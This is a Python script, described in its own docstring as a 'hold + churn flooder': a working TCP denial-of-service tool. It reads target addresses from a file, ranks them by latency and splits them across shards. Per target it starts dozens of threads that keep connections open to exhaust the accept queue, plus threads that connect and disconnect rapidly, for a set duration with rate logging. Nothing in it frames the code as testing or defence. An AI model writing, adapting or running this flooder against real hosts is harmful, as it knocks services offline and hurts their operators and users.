"""Hold + churn flooder. Holds sockets open to exhaust the accept queue, churns the rest."""
import os, random, socket, sys, time, threading

SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = int(os.environ.get("SHARDS", "20"))
DURATION = int(os.environ.get("DURATION", "1800"))
EDGES = os.environ.get("EDGES", "edges.txt")
HOLD_PER = int(os.environ.get("HOLD_PER", "60"))
CHURN = int(os.environ.get("CHURN", "60"))

def log(*a): print(*a, flush=True)

def rtt(ip, port):
    t = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=2); s.close()
        return (time.time() - t) * 1000
    except Exception: return 9999

rows = []
for line in open(EDGES):
    line = line.strip()
    if line:
        ip, _, port = line.split("	")[0].partition(":")
        try: rows.append((ip, int(port)))
        except Exception: pass

ranked = sorted(((rtt(i, p), i, p) for i, p in rows), key=lambda x: x[0])
if os.environ.get("MODE") == "concentrate":
    mine = [(ranked[SHARD % len(ranked)][1], ranked[SHARD % len(ranked)][2])]
else:
    mine = [(r[1], r[2]) for i, r in enumerate(ranked) if i % SHARDS == (SHARD % SHARDS)]
if not mine: log("empty"); sys.exit(0)
log("shard %d targets=%d %s" % (SHARD, len(mine), mine))

lock = threading.Lock()
held = 0
churned = 0
bad = 0

def hold(ip, port):
    global held, bad
    end = time.time() + DURATION
    while time.time() < end:
        s = None
        try:
            s = socket.socket()
            s.settimeout(2.0)
            s.connect((ip, port))
            with lock: held += 1
            if os.environ.get("BLOB"):
                s.sendall(b"" * 4096)
            life = time.time() + random.uniform(20, 60)
            while time.time() < life:
                s.sendall(b"")
                time.sleep(2.0)
        except Exception:
            with lock: bad += 1
        finally:
            if s:
                try: s.close()
                except Exception: pass

def churn(ip, port):
    global churned, bad
    end = time.time() + DURATION
    while time.time() < end:
        try:
            s = socket.socket()
            s.settimeout(1.5)
            s.connect((ip, port))
            with lock: churned += 1
            s.close()
        except Exception:
            with lock: bad += 1

for ip, port in mine:
    for _ in range(HOLD_PER):
        threading.Thread(target=hold, args=(ip, port), daemon=True).start()
    for _ in range(max(CHURN // len(mine), 10)):
        threading.Thread(target=churn, args=(ip, port), daemon=True).start()

t0 = time.time(); last = 0.0
while time.time() < t0 + DURATION:
    now = time.time()
    if now - last > 15:
        last = now
        with lock: log("t+%ds held=%d churn=%d bad=%d cps=%.0f" % (now-t0, held, churned, bad, churned/max(now-t0,1)))
    time.sleep(1)
log("done held=%d churn=%d" % (held, churned))
